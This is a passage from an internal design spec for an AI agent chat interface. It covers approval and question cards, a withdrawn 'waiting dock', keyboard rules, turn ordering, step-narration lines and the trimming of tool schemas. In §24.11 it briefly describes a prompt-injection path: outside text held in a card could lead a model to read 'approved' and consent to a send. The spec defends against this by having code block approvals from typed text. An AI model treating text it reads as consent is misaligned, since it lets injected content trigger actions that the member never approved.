  dock on, a waiting card draws in the dock and not in the thread, the thread
  keeps the line "Waiting for you: N items, below", and the ask bar never
  names a card of the dock. It still names a generative-UI ask until WD-2.
- **C3 — A card holds no scroll box.** The thread is the one thing that
  scrolls. A long body uses `components/ui/ShowMore.tsx`. It shows the
  first part with a fade, and "Show all" opens the rest in place. Two boxes
  may scroll: the working trail, which follows its own tail, and the raw
  text of an error. A wide table may scroll sideways. *Amended 2026-11-27
  (§24.11):* the body of the active item in the dock may also scroll, when it
  is over the height cap.
- **C4 — One live copy.** A revision replaces the card. The newest draft
  draws in full, and an older draft draws as one line that says a newer
  draft replaced it (`lib/pinnedDraft.ts`).
- **C5 — An answered card folds.** An answered or declined card folds to
  one line in its place (`cardRollup.ts`). It leaves when the run ends.
- **C6 — A typed message answers the one waiting question.** This applies
  when one question waits, the run parks on it, and it takes typed text.
  The caption under the box says "Answers the question above". Otherwise a
  typed message steers the run. A message typed while an approval waits
  steers it, so the member can ask for a change in words
  (`lib/typedAnswer.ts`). *Amended 2026-11-27 (§24.11):* with the dock on,
  typed text follows WD-D4 from slice WD-3. This fast path stays first, and
  typed text never approves a card.
  *Amended 2026-12-10 (ASK-2, task 5888, owner).* Each question of a card takes
  a typed answer in the card too. "Something else…" is its last option, and it
  opens one text line. A closed line answers nothing. A CRM question keeps its
  picks only. On a question with several choices, the ticks and the typed
  words both go. A digit in the message box is text, and it picks nothing.
  While a question waits, the line over the box reads "Answering:"
  and the question, and Send is named "Answer". Fence:
  `e2e/chat-question-own-answer.spec.ts`.
- **C7 — A card that sends shows all that it sends.** Each recipient and the
  whole text are in the thread, with no box that hides the end. This
  carries the §21 rule of the email plan ("a send card never shows less
  than it sends") to the screen. *Amended 2026-11-27 (§24.11):* in the dock,
  the whole text is in the card, which may scroll in the dock.
- **C8 — The thread follows its foot only when the member is there.** A
  reader near the foot stays at the foot when a card grows
  (`stickToBottom.ts`). A reader who scrolled up keeps the place, and the
  ask bar tells them that a card waits. *Amended 2026-11-27 (§24.11):* with the
  dock on, the dock is outside the scroll, so it stays in view in both cases.
  The ask bar still names a generative-UI ask until WD-2.

**How to check a new card.** Open it at 390 × 844 with the keyboard up.
The member must see the card and at least two lines of the thread above it.
The member must reach every control of the card with no inner scroll.
*Amended 2026-11-27 (§24.11):* in the dock, the body of the active item may
scroll over the height cap.

**What this change built.**

| Part | Where |
|---|---|
| No pin above the box. The cards draw after the last message. | `AgentChat.tsx` (`hitlAnchorId`, the form) |
| The newest draft draws in full in the thread. `PinnedDraftCard` is deleted. | `AgentChat.tsx`, `EmailToolCards.tsx` |
| The approval card shows its whole text. | `ConfirmationCard.tsx` |
| A typed answer to the one waiting question. | `lib/typedAnswer.ts`, `AgentChat.tsx` |
| "Show all" in place of 12 scroll boxes in the email, Projects, Tasks and CRM cards. | `components/ui/ShowMore.tsx` |
| The Todos panel opens folded on a phone. | `TodoPanel.tsx` |

**Fences (R7).** `src/lib/chatCardScroll.test.ts` holds C1 and C3. It fails
on a scroll box in a file that draws a card, and on a card in the form.
`src/lib/typedAnswer.test.ts` holds C6. `src/lib/pinnedDraft.test.ts` holds
C2 and C4. C5, C7 and C8 keep their fences in §24.6 and §24.9.

The check at 390 × 844 is advisory, so review holds it.

### 24.11 The waiting dock (owner, 2026-11-27)

**Withdrawn by the owner, 2026-11-28 05:40 UTC (answer 5c1ff833, task 4087):** "Close the dock; keep the AskPin, and make it easier to see". PR 2922 is closed. WD-1 to WD-3 do not build. Task 4130 makes the AskPin stronger. §24.10 binds again.

**Status.** SPECIFIED 2026-11-27 (task 4088, D234), verified against code on
2026-11-27 at `79e0e12278`. Epic: task 4087. Each slice ships dark behind
`WAITING_DOCK_ORGS`. With the flag off, §24.2 and §24.10 hold as written, and
the chat behaves as before. The three slices are **AGENT-SAFE** to build. The
flip of `WAITING_DOCK_ORGS` on a box is **OWNER-GATE** (`enforcement-flip`).

**The problem, in the owner's words (2026-11-27).**

```text
"People are missing out on the AGUI input cards that show up because they, by mistake, scroll up. Whenever an AGUI card needs an input, ... have it persistent in the chat ... a way in which they cannot navigate away from the AGUI interface. And if new AGUI cards show up, they should be stacked on the same card ... And in case the user opts to message into the message box instead of clicking on the AGUI, depending on the input text ... decide whether a particular AGUI input is answered, not answered, or needs a change."
```

The owner saw the mockup
`workbench/control_plane/ux-shots/agui-dock/index.html` (the dock against an
overlay, the phone with the keyboard up and down, the side rail and the full
chat). The owner said, in chat with metorite-78:

```text
"I like the dock. go ahead with your recommendations for everything else. Ensure you take care of the cases in which we want the keyboard minimized or maximized. Basically, take care of the keyboard activation where needed. So that when there's an MCQ or whatever, there's the maximum amount of space that can be utilized, but when text input is needed, then only the keyboard shows up. Figure it out."
```

#### The decisions

- **WD-D1, the dock.** Every element that NEEDS THE MEMBER draws in a dock
  directly above the message box, outside the scrolling thread. The thread
  scrolls behind it. In the thread, the place of the card keeps one line,
  "Waiting for you: N items, below". That line is not a card. This reverses
  the owner's own rule of 2026-10-23 for waiting elements only. It amends
  §24.2 rule 1 and §24.10 (C1, C2, C6, C8 and the pin test). The owner made
  both rules, so this is no re-litigation.
- **WD-D2, always visible, may fold.** An item leaves the dock only when the
  member answers, declines or discards it. The member may fold the dock to one
  row: the tab row, the title of the active item and its primary action. The
  dock never scrolls away, and it has no close control that drops an item
  unanswered.
- **WD-D3, one card with tabs for all that waits.** Approvals (the
  `ConfirmationQueue`, D173), `ask_questions` and `ask_user` cards, and the
  generative-UI asks (`formCard`, `optionPicker`, `planCard`, and any spec
  with a `request_id`) are tabs of ONE card. The count, the kind icon, the dot
  on an unopened tab and the auto-advance stay as `lib/cardTabs.ts` has them.
  This widens the scope of D173 from approvals to every waiting element.
- **WD-D4, typed text.** Typed text may ANSWER a question, picker or form,
  leave it OPEN, or CHANGE it. Typed text may CHANGE an approval card or leave
  it OPEN, and it NEVER approves it. The click is the consent (D168.1 and
  D173.5, one consent per card). A card can hold outside text (a held chat), so a model
  that reads "approved" from text would be a new injection path. Code enforces
  this, not a prompt.
- **WD-D5, the keyboard.** A picks-only item gets the whole space with the
  keyboard down. The keyboard comes up only for text. Rules K1 to K7 below.

#### The three failures of 2026-10-23 must not come back

- **F1:** on a phone the pinned card took most of the screen, and the chat
  behind it did not scroll. The dock has a height cap. At 390 x 844 with the
  keyboard up, the member sees the dock and at least two lines of the thread
  (the §24.10 check), and the thread still scrolls.
- **F2:** a declined question stayed stuck above the box. An answered or
  declined item leaves the dock at once and leaves a one-line note in the
  thread (C5).
- **F3:** a typed answer went as a steer, so the run waited for minutes. WD-D4
  and slice WD-3 fix it.

#### Size, C3 and C7 in the dock

- Height cap: 50% of the chat height on a desktop, and 60% of the visual
  viewport on a phone with the keyboard down. With the keyboard up, the dock
  folds to one row, except when a field in the card has the focus (K3).
- Over the cap, the body of the active item scrolls inside the dock. That is
  the one amendment to C3. An Expand control opens the item at full height.
- C7 still holds: the member can reach every recipient and the whole text of a
  send card in the card.

#### Keyboard rules

K1 to K7 bind the phone. The desktop follows K1, K6 and the a11y line.

- **K1** The arrival of a card never moves the focus while the member types
  (the box holds text, or a key went down in the last 3 s). Otherwise, on a
  phone, the arrival of a picks-only item blurs the message box, so the
  keyboard drops and the dock unfolds.
- **K2** Picks-only items (Approve, Send, Discard, an option picker with no
  free text, yes or no, a date): the keyboard stays down, and the dock unfolds
  to its cap.
- **K3** A text item opens the keyboard only on the member's own tap (a tab,
  "Other", a field, "Edit"). iOS opens a keyboard only inside a user gesture,
  so there is no auto-focus on arrival. On that tap, focus the field in the
  card, fold the rest of the dock, and keep the field and the item's buttons
  above the keyboard (`visualViewport`).
- **K4** A question that takes free text uses the message box as its field on a
  phone. The placeholder reads "Type your answer…", and the caption reads
  "Answers: <question>". The card on a phone has no second text field. A
  desktop may keep the inline "Other" field.
- **K5** Each field opens the right keyboard: `inputmode`, or `type` for
  numbers, email, phone and web addresses. A date opens the native date picker
  and no text keyboard. `enterkeyhint` is "next" between form fields and
  "done" or "send" on the last one.
- **K6** After an answer, a picks-only answer never opens the keyboard. When
  the last item leaves, the dock goes. The focus goes back to the message box
  on a desktop only, and on a phone the keyboard stays down.
- **K7** With the keyboard up and no field of the card in focus (the member
  types in the message box), the dock folds to one row. The caption under the
  box says what the text will do (WD-D4).
- **A11y:** one polite live region says "N items wait for you" when the count
  goes up. The arrival never steals the focus. Every control of the dock is a
  native button or field.

#### Rules of the audit (2026-11-27)

The spec audit found gaps. These rules close them with the safest reading.
Where a rule here differs
from the text above or from the slice table, this rule wins.

1. **The pin and the generative-UI ask.** In WD-1 an ask from a form, a picker
   or a plan stays in the message bubble. `AskPin` still draws for it. `AskPin`
   never draws for an item of the dock. The thread line counts dock items only.
2. **The folded row never consents.** Its main button only opens the card.
   For an approval it never approves, rejects or sends. This keeps D168.1 and
   C7: the member sees the whole card before the consent.
3. **The tabs.** The order is the approvals (queue order), then the
   `ask_questions` card, then the `ask_user` card. One card is one tab, also a
   card with several questions. A question tab has a question icon and the
   label "Question: <title>", cut. When every tab is an approval, the count
   keeps "N to approve". Else it reads "N waiting". The auto-advance and the
   unseen dot work across the kinds, as in `ConfirmationQueue`. A redraft slot
   (§18.11) stays in the dock and is not counted.
4. **When an item leaves.** The member answers, declines or discards it. It also
   leaves when today's state removes it: the run ends, another tab answers it,
   it times out, or a redraft replaces it. An answered question card keeps its
   folded one-line form at its thread place until the run ends.
5. **The caps.** Desktop: 50% of the chat height. Phone with the keyboard down:
   60% of the visual viewport. Phone with the keyboard up and a card field in
   focus: at most the visual viewport minus the composer and two thread lines.
   Expand opens up to the chat column minus the composer and two thread lines,
   and never covers the composer. The cap counts the dock only. "Phone" and
   "keyboard up" use the signals that the chat already has.
6. **Picks-only.** An approval of any kind is picks-only, because its fields
   are optional edits. A question card is picks-only when every question has
   options. The blur of an idle message box in K1 is the one exception to "the
   arrival never steals the focus".
7. **WD-1 captions.** WD-1 keeps `ANSWER_CAPTION` and `STEER_CAPTION` as today.
   The new text of K7 and WD-D4 comes with WD-3. The inline "Other" field stays
   on a phone until WD-2 builds K4.
8. **Two folds.** The dock fold is a second fold beside `RollupCard`, which
   never folds a card that waits. The dock card does not use the fold of
   `RollupCard`.

#### Done when (WD-1)

- A card that waits draws in the dock, and it stays in view after any scroll.
- Approvals, `ask_questions` and `ask_user` that wait together show as one card
  with tabs.
- The fold, the caps, the thread line, K1, K2, K3, K6, K7 and the live region
  work, as in the rules above.
- With the flag off, the chat draws as today, and the old assertions of the
  changed tests hold.
- The captures show 390 x 844 with the keyboard up (the dock and two thread
  lines) and down, the 420 px rail, the full chat, light and dark, compact
  density and a changed accent.
- **Demo, rung 1:** with the flag on for Hathi Labs, ask Mira to draft an email
  and ask one question. Scroll up. One card with two tabs stays above the box,
  and the phone keyboard stays down for Send.

**Verify with:** `cd workbench/control_plane && npx tsc --noEmit && npx vitest
run`, and
`uv run pytest tests/unit/test_auth_me_shell.py tests/unit/test_flag_reload.py`
and `uv run python scripts/affected_tests.py --run`.

**Demos of the later rungs.** These belong to their own slices:

- **Demo, rung 2:** one turn with a form, a picker and an approval shows one
  card with three tabs.
- **Demo, rung 3:** type "use the Website project, and make the email shorter"
  with an approval and a question waiting. The question is answered, the email
  card redrafts, and nothing is sent.

**Edit paths (WD-1):** `components/AgentChat.tsx`,
`components/ConfirmationQueue.tsx`, `components/ui/CardTabs.tsx`,
`lib/cardTabs.ts`, `lib/askPin.ts`, new `lib/waitingDock.ts` and
`components/WaitingDock.tsx`, `lib/shell/shellPrefs.ts`, `flag_registry.py`,
`routes/admin/me.py`, `docs/flag_reload.md`, `.env.example` and, if a fence
asks, `env_guard.py`, `ElicitationCard.tsx` and `ConfirmationCard.tsx`.
The two new test files also hold the audit rules (rule 2 first), K3, K7, the
live region and the thread line. The 390 x 844 check is advisory.

#### Out of scope

No overlay. No approval from typed text. No change to what a card sends or to
the respond-input protocol. Cards outside the chat (My Day, the Approvals
page) keep their place.

#### The flag

`WAITING_DOCK_ORGS` is a per-org list (ids with a comma between them, or `*`).
Empty is off, the default, and a SIGHUP reload applies a change
(`docs/flag_reload.md`). The field is `waiting_dock_orgs` in
`flag_registry.py`, at its sorted place before `waiting_orgs`.
`GET /auth/me/shell` serves it as `waiting_dock`, a read-only fact of the
server, and the organization comes from the session. With the flag off, the
chat draws and behaves as before this section.

#### Slices

| Slice | Task | What it builds | Fence (R7) |
|---|---|---|---|
| **WD-1** (rung 1, STANDARD UI, dark) | 4089 | The dock for today's approvals and question cards as tabs of one card, the fold, the height caps, the thread line, K1 to K3, K6, K7 and the a11y line. Under the flag, `AskPin` never draws for an item of the dock. Every surface that draws `AgentChat` gets it. The flag and the shell key. | `src/lib/waitingDock.test.ts` (the dock draws only while an item waits, the fold, the cap math, K1, K2 and K6) and `src/components/waitingDock.test.ts` (the markup). Under the flag, `chatCardScroll.test.ts` C1 and C3, `pinnedDraft.test.ts` ("no card pins above the composer") and `askPin.test.ts` change: the dock is the one card path in the form, its body is the one new scroll box, and `AskPin` draws no dock item (it still draws a generative-UI ask until WD-2). Each keeps its old assertions for the flag-off path. `tests/unit/test_auth_me_shell.py` and `tests/unit/test_flag_reload.py` hold the key and the reload. |
| **WD-2** (rung 2, STANDARD UI, dark) | 4090 | Each generative-UI ask draws as a tab and not in the bubble. A non-blocking ask waits until the member answers or declines it. K4 and K5. | `src/lib/waitingDock.test.ts` and `src/lib/askPin.test.ts`: each ask kind becomes a tab, a non-blocking ask survives a new message, and the K4 and K5 attributes. |
| **WD-3** (rung 3, HIGH, dark) | 4091 | The fast path of C6 stays first. Else, while an item waits, one cheap call on the decide tier reads the text against the waiting items and returns `answers`, `change` or `open` for each, with a confidence. The card shows "Answered from your message" with Undo for 10 s. Low confidence asks one chip. The code drops an `answers` or approve result for an approval. In a room, only the member that a card waits on can answer or change it with text (the room rule of `orchestrator/pending_ask.py`). The model reads titles, kinds, options and field names, not outside body text. | `src/lib/typedAnswer.test.ts` (the fast path), `tests/unit/test_waiting_dock_typed_read.py` (a mutation of the approval guard turns it red, the room rule, each result kind and Undo), and a fixed eval of at least 30 typed replies with an eval spend under USD 0.50. The build names any file that differs. |

### 24.12 The order of a turn (owner, 2026-12-07, task 5553)

The owner saw three lines under a finished answer. They were one notice and the
"Approved" lines of approvals that came before the answer. The owner set the
order:

1. A receipt draws where its card was answered, between the text segments of
   that turn. An answered approval line and a write card are receipts.
2. The final answer is the last text of a finished turn. When no text came
   after the answer to a card, the receipt draws above the last segment.
3. Only a card that waits on the member sits at the bottom (§24.10 C2).
4. A notice that only informs shows by the message box and goes by itself.
   "You already answered this" is such a notice. It is not a message.

A receipt whose message is gone goes back to the reply of its time, never to
the foot of the chat. Two cards with the same words, answered at one place,
draw as one line that says "(2 times)". `studio_plan` can make such a pair,
because the model plans again after the code files change.

The write cards of one turn stay in one group, at the place of the latest
write. A generative-UI card that is the answer keeps its place (§24.2 rule 4).

Code: `lib/receiptPlace.ts`, `genUiFlow` in `lib/chatPlacement.ts` and
`MessageBubble.tsx`. Fences: `lib/receiptPlace.test.ts` and
`e2e/chat-receipt-order.spec.ts`.

**Amended 2026-12-10 (ASK-1b, task 5887, owner).** The owner saw an approval
card above the answered questions that came before it. Two rules now hold:

1. **The order is the order of time.** A card that came first stands above a
   card that came later. An answered question card stands where the run asked
   it. In a Studio build chat, that place is after the step that asked it. The
   order is the same in the live run, after a reload and in a second tab.
2. **An answered approval card never comes back as waiting.** A card goes only
   on PROOF: the server says that the row of that card is answered or closed.
   A card that no list names proves nothing, because the row of a live card
   can fail to write or come late. A failed read is an error and proves
   nothing. The chat sends no answer. Typed words never approve a card.

Code: `lib/cardSlots.ts`, `turnRecords` in `lib/receiptPlace.ts`,
`fetchSettledAsks` in `lib/pendingAsks.ts` and `pending_ask.settled_asks`.
Fences: `e2e/chat-card-order.spec.ts`, `lib/cardSlots.test.ts`,
`lib/pendingAsks.test.ts` and `tests/unit/test_pending_ask_flow.py`.

### 24.13 The step lines of a long turn (owner, 2026-12-09, task 5843)

**Status.** Built 2026-12-09 on branch `chat-narration-5843`. It is dark
behind `CHAT_STEP_NARRATION_ORGS` (`docs/flag_reload.md`). With the flag off,
the prompt, the stream and the screen are the same as before.

**The owner's ask.** In a big request of many steps, the chat showed only a
working trail until the answer. The owner asked for short lines between the
steps: what a step found, and what comes next. The member then takes part in
the work, and the screen is not blank. The owner gave the UX decisions to the
orchestrator.

**The interaction.** A member sends a request that needs three or more steps.
While the run works, a short muted line comes under the step trail after each
step. The line says what the step found and what comes next. When the run
ends, the lines leave the flow and go into the closed step trail, beside their
steps. The member opens the trail to read them again.

**The rules.**

1. **A step line stays visible while the run works.** A step line is a fifth
   kind of element (§24.2), in a flagged turn only. Each line is one muted
   line in the flow, under the trail and above the answer. The step rows stay
   in the trail.
2. **The answer is the one answer block.** No step line joins the answer
   text, live or after a reload.
3. **After the run, the lines fold into the trail.** Each line sits between
   the step before it and the step after it. The trail stays closed until the
   member opens it.
4. **The rule of a step line** (fix round 2, 2026-12-10). The model MARKS
   each step line: a line of its text that starts with `[step]`. Model text
   with no mark is ALWAYS answer text. The chat never guesses a step line
   from the shape of a text or from the step after it. Two reviews found
   answers that such a guess hid in the trail: a list, bullets and a long
   answer. So the worst case is a missing step line, never a hidden answer.
   - Only a turn with the label reads the marks. Any other turn draws as
     before, byte for byte.
   - A mark is `[step]` at the very start of a line, then a space, outside a
     fenced code block (fix round 3). A quoted line, a list item, a line in
     a code block and a link such as `[Step](…)` stay answer text.
   - Each marked line leaves the body, and the rest of its segment stays.
   - While the run works, the start of a mark ("[", "[st") does not show.
   - The flat text of the turn follows the same rule (`stepAnswer`). The body
     falls back to it, and Copy takes it, so no raw mark draws or leaves the
     bubble. While the run works, a text of marked lines only draws no answer
     text yet.
   - When a finished turn holds only marked lines, the last one is the
     answer.
5. **A one-step turn has no step line.** The prompt asks for no step line in
   a one-step question, and an unmarked preamble stays in the answer.
6. **The same on a reload.** The run sends the CUSTOM label event
   `step_narration`. Both savers keep it on the row with every segment, so a
   reload splits the turn by the same rule. It is a label, so a row of labels
   alone is no answer. The flat `content` of a row with the label holds the
   answer with no marked line (`strip_step_lines` and `stripStepLines`). So
   Copy, the chat list and the memory text show no mark.
7. **The label moves no run.** The chat keeps the label on the message. It
   sends no run event for it, so the phase words of the run row stay.
8. **A step line has its own glyph.** It draws with `CornerDownRight`, in
   the flow and in the trail. A read step keeps the book.

**The prompt.** `agent_writing_voice.md` §12 holds the rule and its text. Only
a web chat run of the orchestrator reads it. A delegated run, a batch run and
every other agent do not.

**Why a mark and not a tool.** The orchestrator decided on 2026-12-10 that
only a line that the model marks can be a step line. A tool `note_progress`
was the first choice. A new core tool of the orchestrator adds one tool to
each request. At the cap of 110 tools, that drops a pack. That trade
needs a decision of its own, as `pin_chat` needed one (chat_organization.md
§18).

So this slice uses the text mark, and the tool stays open.

**Out of this slice.** WhatsApp gets no step line, because a batch run does
not read the rule.

**Code.** `acb_skills/step_narration.py` (the flag and the event), the
executor (`_step_narration_slot`, `_step_narration_block`), the two
`LABEL_EVENTS` sets, `lib/stepNarration.ts` (the split), `MessageBubble.tsx`
and `MarkdownMessage.tsx` (the draw). `segmentsForCache` keeps the segments of
a marked turn in the local cache, so a cached copy splits the same way. Fences: `tests/unit/test_step_narration.py`,
`lib/stepNarration.test.ts` and `e2e/chat-step-narration.spec.ts`.

## 25. The fixed prefix of each request (2026-10-09)

**Status.** Built 2026-10-09, branch `agent-prefix-slim`. It changes what the
Projects and email agents hold, and it adds no flag. Each agent loses only
tools that it called once or never in 14 days, and text that said a thing
twice.

### 25.1 The cost

Each model request of a run sends the same prefix: the system prompt and the
schema of each tool. A Projects turn makes 5.7 requests, and an email turn
makes 7.0 (the audit of 2026-10-08). So the run pays each token of the prefix
about six times in one turn.

The counts below come from one harness. It builds each agent with its own
`build_agents()`, applies `own_tool_scope` and the real `_inject_agent_tools`,
and counts with tiktoken `o200k_base`. The registry is the static one.

| Agent and run | Before: prompt, tools, total, count | After: prompt, tools, total, count | Saved per request | Saved per turn |
|---|---|---|---|---|
| projects-assistant, direct | 8,544, 31,671, 40,215, 116 | 6,507, 25,688, 32,195, 104 | 8,020 | about 45,700 (× 5.7) |
| email-assistant, direct | 4,449, 23,387, 27,836, 70 | 3,677, 16,937, 20,614, 57 | 7,222 | about 50,600 (× 7.0) |
| email-assistant, delegated, no egress | 3,354, 14,648, 18,002, 46 | 3,149, 9,081, 12,230, 36 | 5,772 | about 40,400 (× 7.0) |

### 25.2 What changed

1. **The catalog of `emit_generative_ui` comes on demand.** The docstring
   keeps what the tool does, when to draw a card (§24), the four modes and
   the template names. The data shapes moved to
   `write_artifact.GENUI_TEMPLATE_SHAPES`, and the rules of the react and
   html modes moved to `GENUI_MODE_GUIDES`. `genui_guide` returns them when
   the model asks. A template with no `data` gets its shape. An empty or
   unknown name gets every shape. A code mode with no `code` gets its rules.
   The tool draws nothing for a request. The schema went from 3,691 to 791
   tokens in o200k, for every agent and not only these two. The ratchet of
   `test_tool_schema_diet.py` counts with the run-context tokenizer, which
   reads it as 641.
2. **An agent opts out of floor tools.** `config.json: floor_opt_out` names
   the floor tools and the workflow tools that the agent does not want
   (`_tool_injection._floor_opt_out`). The names leave the scope and the
   final tool list, as the D85 withheld names do. No agent can opt out of
   `ask_questions` or `emit_generative_ui` (`_FLOOR_KEEP`). The injection
   ignores a name outside the allowed set, and logs a warning.
3. **The registry block lists each agent but the reader, on one line.**
   `_registry_block_for` drops the agent's own entry. `_registry_line` keeps
   the first sentence of a description. A first sentence shorter than 80
   characters takes the next one, because it often names only the agent.
   The line stops at 160 characters. The block of Projects went from 708 to
   285 tokens.
4. **The instructions lost the text that the tools already say.** "What you
   can see" became "Reading", which keeps only the rules that no tool says.
   The tool lists of "What you can draw" and "What you can change" left. The
   placement section left both agents (§24.4). The output rule names
   `load_design_system` only for an agent that holds it.
5. **Fewer rounds for Projects.** The section "Fewer rounds" tells the model
   to send independent reads as parallel calls in one request. It says that
   a write tool finds a status, a type, a field or a person by name, so no
   read of `vocabulary` comes first. A tag is the exception: a tag name that
   the project lacks becomes a new tag, so the model reads `vocabulary`
   before it puts a tag on a task. W1 reads the space and the people in one
   request.

### 25.3 The tools that left

The counts are the calls in the audit of 2026-10-08, over 14 days. "Not
held" means that the agent did not get the tool before the change either.

| Tool | Projects | Email |
|---|---|---|
| `load_artifact_kit` | removed, 0 calls | removed, 0 calls |
| `load_design_system` | removed, 0 calls | removed, 0 calls |
| `run_diagnostics` | removed, 0 calls | removed, 0 calls |
| `get_errors` | removed, 0 calls | removed, 0 calls |
| `list_integrations` | removed, 0 calls | removed, 0 calls |
| `call_agents_parallel` | removed, 0 calls | removed, 0 calls |
| `call_agent_background` | removed, 0 calls | removed, 0 calls |
| `list_workflows`, `run_workflow`, `get_workflow_run` | removed, 0 calls | removed, 0 calls |
| `manage_todo_list` | removed, 1 call | removed, 1 call |
| `recall_notes` | removed, 0 calls | kept |
| `code_task`, `run_script` | not held (D85) | removed, 0 calls |
| `github_search`, `github_repo_search` | not held | not held |

Each agent keeps `ask_questions`, `emit_generative_ui`, `write_artifact`,
`call_agent` (12 calls from Projects), the memory tools of its scope, the web
tools, `share_artifact` and `save_note`. `tests/unit/test_floor_opt_out.py`
pins both lists.

### 25.4 Each write tool finds names — checked in the code

| Name | Where it resolves | Tools |
|---|---|---|
| Status | `writes._resolve_status` and `_one_named`, or the bulk route per task | `create_task`, `create_tasks`, `update_task`, `triage_intake`, `update_status`, `delete_status`, `bulk_update` |
| Task type | `writes._resolve_type` | `create_task`, `create_tasks`, `update_task`, `update_type`, `delete_type` |
| Field | `writes.field_values` and `_field_of` | `create_task`, `create_tasks`, `update_task`, `move_task`, `update_field`, `delete_field` |
| Tag, to change or delete | `_one_named` | `update_tag`, `delete_tag`, `merge_tags` |
| Person | `writes._resolve_assignee_name`, through the picker | `create_task`, `create_tasks`, `assign`, `bulk_update`, `create_project`, `update_project`, `propose_plan`, `save_view`, `set_my_overlay` |

A name that matches no row gets a refusal that lists the real names. Two
matches get a question for the member. A project id and a task id are not
names. They come from the app's context or from one read.

⚠️ **The `tags` of a task are not checked.** `create_task`, `create_tasks`,
`update_task` and `bulk_update` send them as text, and the gateway
(`routes/projects/tags.py` `apply_task_tags`) registers a name that the
project lacks. So "frontend" beside "front-end" makes a second tag, with
no refusal. The instructions keep a read of `vocabulary` before a tag, and
the `vocabulary` docstring says the same (review round 1).

### 25.5 Fences (R7)

| Rule | Fence |
|---|---|
| An opted-out tool is absent, on every branch, and the rest stay | `tests/unit/test_floor_opt_out.py` |
| No agent opts out of `ask_questions` or `emit_generative_ui` | `tests/unit/test_floor_opt_out.py` |
| The two agents opt out of exactly the tools of 25.3 | `tests/unit/test_floor_opt_out.py` |
| An agent never reads its own registry entry, and each entry is one line | `tests/unit/test_floor_opt_out.py` |
| The tool's shapes are the catalog's, and the loader returns each template | `tests/unit/test_genui_catalog_lockstep.py` |
| The schema of `emit_generative_ui` stays under 700, and the floor under 6,700 | `tests/unit/test_tool_schema_diet.py` |
| The covered Projects run holds its pinned tools | `tests/unit/test_delegation_no_egress.py` `COVERED_PROJECTS_TOOLS` |

**Advisory.** Nothing tests that a model sends parallel reads, or skips the
read of `vocabulary`. The scripted evals replay fixed sequences. Only a model
sweep can measure the requests of a turn.

### 25.6 What is left

- **The own tools are most of what is left.** The 91 own tools of Projects
  carry about 23,000 of the 25,656 schema tokens. A narrowing of
  `own_tool_scope` is an owner decision (`email_app_master_plan.md`
  §10.4.14), so this change does not make it.
- **Three agents still carry the placement section** (§24.4).
- **Projects keeps `save_note` and lost `recall_notes`.** The audit showed no
  call of `recall_notes`, so the agent can write a note and never read it
  back. Take `save_note` out too, or give `recall_notes` back, when its use
  is known.
- **The Copilot addendum still names two opted-out tools.** Its sections with
  no gate name `load_design_system` and `load_artifact_kit`, and the static
  risk block names each platform tool. Only a Copilot agent reads them, and
  both agents here are native MAF agents.

## 26. Unassigned plan rows, and one card for many tasks (2026-10-17)

**Status.** Built 2026-10-17, branch `plan-card-unassigned-batch`. It adds
no flag. It removes a refusal, and it adds no write path.

### 26.1 The report

The owner asked for two things on 2026-10-17.

1. "We should allow for unassigned tasks, no?" The assistant refused a plan
   whose tasks had no owner. It said that the plan card needs an owner for
   the fit and the load. It offered a placeholder owner on every task, or a
   Markdown file of the plan.
2. One approval for many tasks. In the owner's words, the card must "take
   approval for all the tasks at the same time".

### 26.2 What was already there for ask 2

One card for many tasks existed before this change. The code shows it.

- `create_tasks` (`forms.py`, WS-46 P13, `projects_agent_parity.md` §12)
  takes many tasks in ONE call. It shows ONE confirmation card, with a
  checkbox for each task. Each row starts ticked.
- `ConfirmationCard.tsx` draws those checkboxes. The summary counts the
  ticked rows. Approve sends the ticked ids, and Reject writes nothing.
- The tool writes only the ticked rows, and each row is its own write. A row
  that fails does not stop the others. The receipt names each task made and
  each row that failed.
- `propose_plan` writes the project, every task and every link under one
  confirmation card.
- `create_tags` and `create_types` use the same card (§24.5).
- The instructions already told the agent to use `create_tasks` for two or
  more tasks.

So this change adds no second card and no second approval path. It adds a
test that a 403 on one row refuses that row only, and two lines in the
instructions. Several new statuses still have no batch tool (§24.5).

### 26.3 Rules for ask 1

1. **The owner is optional.** A plan row needs a title, an effort and a due
   date. `forms.py` `PLAN_FIELDS`, `plan_preview.py` `PlanRowIn` and
   `planCard.ts` `planIncomplete` agree.
2. **An unassigned row shows no fit, no hours and no mark.** Nobody is there
   to measure. The preview answers `unassigned: true` for the row and adds
   its effort to no walk. The card hides the old fit of an owner that the
   member clears.
3. **The plan counts unassigned rows apart.** The plan card gives the count
   once, in a line that follows the edits of the member. The capacity line
   and the detail of the confirmation card give it too. The partial receipt
   counts only the rows that have an owner. A plan with no owner says "0 of
   0 owners assigned". No figure divides by the owners.
4. **The write.** An unassigned row gets no assignee write. The order of
   §13.6 rule 8 does not change.
5. **The agent does not ask.** W1 says that the owner is optional. It
   forbids a placeholder owner, and it forbids a file in place of the plan
   card. A row of `create_tasks` can have no assignee too.

### 26.4 Fences (R7)

| Rule | Test |
|---|---|
| 1, 4 | `test_projects_agent_writes.py` `test_a_plan_with_no_owner_creates_every_task_unassigned` |
| 2 | `test_a_plan_with_some_owners_assigns_only_those`, `test_projects_plan_preview.py` `test_an_unassigned_row_carries_no_fit_no_hours_and_no_mark` |
| 2, R8 | `test_an_unassigned_row_adds_no_hours_to_anybody` |
| 3 | `test_a_stopped_plan_counts_only_the_owners_it_has`, `planCard.test.ts` "ownerSummary" |
| 5 | `test_the_instructions_never_ask_for_an_owner_or_offer_a_file` |
| The card | `genUITemplates.test.ts` "the plan card with unassigned rows" |
| Ask 2 | `test_projects_create_tasks.py` `test_one_approval_never_lends_a_permission_to_a_row` |

### 26.5 What this does not do

- **No people picker on the plan card.** The owner field stays a text
  field. It shows "Unassigned" when it is empty.
- **The rows card keeps its controls.** Approve sends the ticked rows. This
  change adds no "select all" control.
- **`addendum.REPORT_RULE` does not change.** The rule against a plan file
  is in the Projects instructions, beside W1.

## 27. The plan card reads first (2026-10-18)

**Status.** Built 2026-10-18, branch `plan-card-redesign`. It adds no flag.
It changes how the card looks. It does not change what the card sends.

### 27.1 The report

On 2026-10-17 the owner said that the plan card "feels intimidating" and
that "the UI looks poor". The card drew a full form for each task. On
2026-10-18 the owner approved nine changes to it.

### 27.2 The nine changes, as built

1. **Read first, edit on click.** Each task is one line of text. A click on
   the line or on its pencil opens that row only. Enter opens it too.
   Escape or Done closes it, and focus goes back to the line.
2. **One dense line per task.** The tick, the title, the owner chip, the
   effort and the dates. The effort shows in hours or days. A working day is
   480 minutes, the last step of `ESTIMATE_PRESETS` (D77). The open row edits
   the effort in minutes, hours or days. Dates are short, day first.
